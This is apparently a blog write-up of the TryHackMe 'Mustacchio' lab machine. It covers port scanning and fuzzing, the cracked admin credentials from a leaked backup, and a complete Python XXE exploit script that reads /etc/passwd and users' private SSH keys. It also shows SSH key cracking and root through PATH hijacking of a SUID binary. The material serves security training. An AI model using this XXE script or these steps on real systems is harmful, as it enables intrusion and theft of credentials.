---
layout: post
title: "Writeup THM Mustacchio"
cover: /writeup_mustacchio/mustacchio.png
platform: TryHackMe
machine: Mustacchio
os: Linux
ip: 10.64.158.92
difficulty: Easy
---
Today we will do the Mustacchio machine on TryHackMe.

First, we will check if we have a connection to the machine.

![Ping target machine](/writeup_mustacchio/ping_icmp.png)

As we can see, we sent an ICMP echo request and got a reply back, so we have connectivity with the machine.

##Acknowledgment

Now we will move on to the reconnaissance phase.

![nmap-scan](/writeup_mustacchio/nmap-ports.png)

```bash
sudo nmap -n --min-rate 5000 -p- -sS --open -Pn -vvv 10.64.158.92 -oG ports
```

As we can see, Nmap found 3 open ports: 80, 22, and 8765.

I will be exporting it in grepable format to the ports file, because I have a function in my  `.zshrc`  that extracts all the scanned ports from a machine.

In case you want the function, here is the code so you can put it in your .bashrc or .zshrc (depending on which shell you use):

```bash
function getports() {
    if [ -z "$1" ] || [ ! -f "$1" ]; then
        echo "[!] Usage: getports <nmap_greppable_file>"
        return 1
    fi

    ports="$(grep -oP '\d{1,5}/open' "$1" | awk -F'/' '{print $1}' | xargs | tr ' ' ',')"
    ip_address="$(grep -oP '\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}' "$1" | sort -u | head -n 1)"

    echo -e "\n[*] Extracting information...\n"
    echo -e "\t[*] IP Address: $ip_address"
    echo -e "\t[*] Open ports: $ports\n"

    echo -n "$ports" | xclip -sel clip
    echo -e "[*] Ports copied to clipboard!\n"
}
```

![scan-version](/writeup_mustacchio/version-scan.png)

As we can see, these are the port version scan results

First, we will go to port 80 to see what content is hosted on it.

![](/writeup_mustacchio/port80.png)

As we can see, at first glance there is nothing interesting.

We will inspect the source code a bit to see if there is anything strange commented out.

![](/writeup_mustacchio/code-inspec80.png)

Hmm, nothing interesting apparently.

We go to the "About" section and see that it contains an image and strange words that look like Latin.

![](/writeup_mustacchio/about-page.png)

You might think there’s some strange text hidden among these words, but no... that’s not the case.

Or you might also try downloading this image to see if it has any strange metadata, but that's not it either.

![](/writeup_mustacchio/analyzing-photo.png)

Now we go to the "Gallery" section, where we come across several images.

![](/writeup_mustacchio/gallery-page.png)

Here you might think that at least one of the images has to contain something, but no—if you analyze them, you will only waste time.

Let's go to the "Blog" section.

![](/writeup_mustacchio/blog-page.png)

Same thing, we don't see anything interesting.

Finally, we go to the "Contact" section.

![](/writeup_mustacchio/contact-page.png)

Here we finally see something that breaks the pattern of what we saw earlier.

We test by entering fake data to see where it sends them.

When we submit our fake data, nothing happens—it just appends all the fields and data into the URL.

![](/writeup_mustacchio/send-data.png)

At this point, what we could do is directory fuzzing.

![](/writeup_mustacchio/fuzzing.png)

```bash
wfuzz -c --hc=404 -w /your/list.txt -t 200 http://10.64.158.92/FUZZ
```

When running fuzzing, we find two directories: images and custom. We will go for custom, as it is the one that caught my attention the most.

When going to the custom directory, we find 2 folders.

![](/writeup_mustacchio/custom-directory.png)

We will go into the css folder first to analyze its contents.

![](/writeup_mustacchio/css-directory.png)

We found 2 .css files, which—to be honest—you shouldn't bother paying attention to, as they are just stylesheets that help improve the look of the page.

But that doesn't mean there couldn't still be something strange left commented out—let's check it just in case.

![](/writeup_mustacchio/mobilecss.png)

Upon analyzing the  `mobile.css`  file, we didn't find anything unusual.

The same applies to  `style.css`  as well

Alright, lastly, let's go to the js directory.

Well, there’s one particular file here that catches my eye.

![](/writeup_mustacchio/js-directory.png)

We see the file  `users.bak`  , which, judging by the extension, I assume is a user backup.

Let's download it to analyze it.

![](/writeup_mustacchio/users-bak.png)

Upon attempting to read the file, we see that it is a binary.

We will use the  `strings`  command to try to read something from the file.

![](/writeup_mustacchio/strings-usersbak.png)

As we can see, it is an sqlite3 file, and further down we can see what appears to be a username and an SHA-1 hashed password.

Anyway, we can analyze this file with sqlite3, because if we run the file command and specify the file, it reports that it's a SQLite 3 database.

![](/writeup_mustacchio/sqlite3.png)

Alright, we have the user admin and this hash : 1868e36a6d2b17d4c2745f1659433a54d4bc5f4b

We can use websites like <https://crackstation.net> to crack this hash.

We'll use this website since it has precomputed hashes, so we don't have to brute-force this hash.

![](/writeup_mustacchio/crackstation.png)

As we can see, CrackStation managed to crack this hash, and the plaintext password is: "bulldog19"

Alright, so the question now is: where can I use these credentials?

Well, if we check our Nmap scan, we can see port 8765—let's take a look at it.

![](/writeup_mustacchio/credential-check-port.png)

When accessing this web server on port 8765, we are shown this:

![](/writeup_mustacchio/admin-panel.png)

As we can see, it's an admin panel where we could now try entering the credentials we obtained from  `users.bak`  .

![](/writeup_mustacchio/probing-credential.png)

Awesome, we logged into this admin panel with those credentials!

![](/writeup_mustacchio/adminpanel.png)

Well, we see that the webpage asks us to add a comment, let's do it.

![](/writeup_mustacchio/comment-page.png)

When we click the submit button, the following is displayed:

![](/writeup_mustacchio/comment-page2.png)

It seems it wants us to add the  `name`  ,  `author`  , and  `comment`  fields; let's run another test sending those fields.

![](/writeup_mustacchio/fields-comment.png)

And when I try to send it... nothing happens; the request wasn't processed.

![](/writeup_mustacchio/comment-page2.png)

At that point, I decided to take a look at the website to see how it interpreted those fields and to check if we were getting the expected output for our data

When we checked out the website, we came across this big surprise

![](/writeup_mustacchio/inspection-web.png)

We had a .bak file and supposedly an SSH key from our friend Barry

First, let's download the .bak file

![](/writeup_mustacchio/download-bak.png)

All right, upon analyzing the file, we were surprised to find that it is an XML text file; it appears to contain what might be the structure of the page's comments.

![](/writeup_mustacchio/analyzing-xml.png)

Let's copy the contents of the XML file and test it on the website.

![](/writeup_mustacchio/comment-xml-structure.png)

When we sent this structure in XML... the data output was displayed to us

![](/writeup_mustacchio/xml-output.png)

At that point, I began to suspect that an XXE attack might be underway.

What is it?

An XXE attack is an attack in which you can send a malicious XML structure to the server so that it attempts to parse it, and the response allows you to view, for example, unauthorized files on the server.

Let's give it a try, then

First, we need to copy the structure required for the comments field exactly as it is.

![](/writeup_mustacchio/xxe-test.png)

Nowadays, we can find malicious XXE constructs online; here's an example

![](/writeup_mustacchio/example-xxe.png)

We'll have to copy that XML code structure and see if we can figure out how to read the /etc/passwd file.

Our clean XML code should look like this so we can send it to the server and wait for the output

![](/writeup_mustacchio/estructure-xxe-payload.png)

("Remember that you must always place the entity in a valid field in the XML; otherwise, the XXE will not execute.")

When we send our payload, the server's response is... Success! We managed to execute the XXE!

![](/writeup_mustacchio/xxe-success.png)

Well, now that we've validated the vulnerability, why don't we write a Python 3 script to automate this?

First, we'll need to intercept the data request before it reaches the server.

In this case, we'll be using Burp Suite, which acts as an intermediary proxy, intercepting the request before it reaches the server

When we intercept the request, we see this

![](/writeup_mustacchio/intercept-data.png)

Our URL-encoded XML structure is being sent via an XML parameter.

Here's the Python 3 script so you can run it:

```python
#!/usr/bin/python3

import requests
import os
import urllib.parse
import urllib.request as urllib2
import http.cookiejar as cookielib
import re


def filtrar_br_a_p(entrada: str) -> list[str]:
    patron = r"<br\b[^>]*>(.*?)(?:<p\s*/?>|</p>)"

    coincidencias = re.findall(patron, entrada, flags=re.DOTALL | re.IGNORECASE)

    return [dato.strip() for dato in coincidencias if dato.strip()]


session = requests.Session()

os.system("clear")

print("[*] Enter the machine's IP address\n")
address = input("")
url_xxe = f"http://{address}:8765/home.php"
url_login = f"http://{address}:8765/auth/login.php"

print("\n[*] User: \n")
user = input("")
print("\n[*] Password:\n")
password = input("")
print("\n[*] Logging in\n")

data_form = {"user":f"{user}", "pass":f"{password}", "submitted":"1"}

r = session.post(url_login, data = data_form)


if r.status_code == 200:
	print("[*] Logged In\n")
	cookies_login = session.cookies.get("PHPSESSID")
	print("[+] Displaying session cookies: ", cookies_login)
else:
	print("[*] Error")
	exit()

while True:

	print("\n[*] Enter the file path\n")
	path = input("")

	print("\n[*] Sending a payload\n")

	data_xxe = f"""<?xml version="1.0" encoding="UTF-8"?>
	<!DOCTYPE data [
    	<!ENTITY xxe SYSTEM 'file://{path}'>
	]>
	<comment>
  		<name></name>
  		<author></author>
  		<com>&xxe;</com>
	</comment>"""

	urllib.parse.quote_plus(data_xxe)
	session_xxe = {"PHPSESSID":cookies_login}
	r = requests.post(url_xxe, data={"xml": data_xxe}, cookies = session_xxe)
	print(
    	re.sub(
        	r"<input.*?</h3>", "", "\n".join(filtrar_br_a_p(r.text)), flags=re.DOTALL
    	).strip()
	)	
```

Okay, using my code, we can verify that we can view directories such as /etc/passwd

![](/writeup_mustacchio/exploiting-xxe.png)

Looking at the /etc/passwd file, we see two existing users: barry and joe

Let's see if any of these have their private key so we can connect

![](/writeup_mustacchio/id-rsa-barry.png)

Come on! We have Barry's private key.

Just to be on the safe side, let's see if Joe has it on display too

![](/writeup_mustacchio/id-rsa-joe.png)

This guy really knows his stuff when it comes to security.

So, what do we do now? We log in, obviously, like this:

![](/writeup_mustacchio/connecting-to-server.png)

And finally, we do this:

```python
chmod 600 id_rsa
```

Now all we have to do is log in and wait

![](/writeup_mustacchio/encrypted-rsa.png)

Oh no, Barry encrypted his private key with a password.

That's no problem for us; we'll crack it this way

![](/writeup_mustacchio/cracking-id-rsa.png)

We'll use the ssh2john tool to extract the hash of barry's private key and then try to crack it

![](/writeup_mustacchio/passig-hash-to-textpng.png)

That's it! We managed to crack his private key.

![](/writeup_mustacchio/crack-finally.png)

Now let's try to connect to the machine using your private key

![](/writeup_mustacchio/connect-to-ssh.png)

Great, we're in!

Now let's look at the user.txt file

![](/writeup_mustacchio/user-txt.png)

All right, now it's time to elevate our privileges to root.

I started by checking to see if we had any assigned privileges, but there weren't any.

![](/writeup_mustacchio/checking-privileges.png)

Let's list the SUID binaries 

![](/writeup_mustacchio/listing-suid.png)

Well, we see something interesting in the “joe” folder—let's see what it is.

![](/writeup_mustacchio/checking-suid-joe.png)

Hmm, it's a compiled binary; let's try to see the readable strings using the  `strings`  command

![](/writeup_mustacchio/strings-live-log.png)

It appears to be a live Nginx log event analyzer; let's see how we can inject a command

![](/writeup_mustacchio/testing-suid.png)

If we take a closer look and run the  `strings`  command on the file again, we can see that it performs a  `tail`  operation on the Nginx log files.

![](/writeup_mustacchio/tail.png)

This could be a fatal error, since the full path to the binary is not specified; its default path is /usr/bin/tail, but this is not specified in the compiled binary.

If we want, we can analyze the relevant file using Ghidra.

All right, to exploit this binary, we can use a technique called “Path Hijacking.”

It is a hijacking of the path that we control or modify for our own benefit

First, in the tmp folder, we'll create a file named “tail” and add the following content to it:

![](/writeup_mustacchio/testing-path.png)

Next, we'll grant it execute permissions since it's a Bash script that will spawn a Bash shell for us.

And finally, we'll add the /tmp directory to our PATH variable

![](/writeup_mustacchio/exporting-tmp.png)

Whenever we encounter this type of situation when exporting the path where we created the malicious binary, we must place it first in the entire path

This is because the system scans our environment variable for the first match of the binary in question

And finally, we run the SUID binary

![](/writeup_mustacchio/root.png)

And as we can see, we've run the binary and are now root—congratulations!
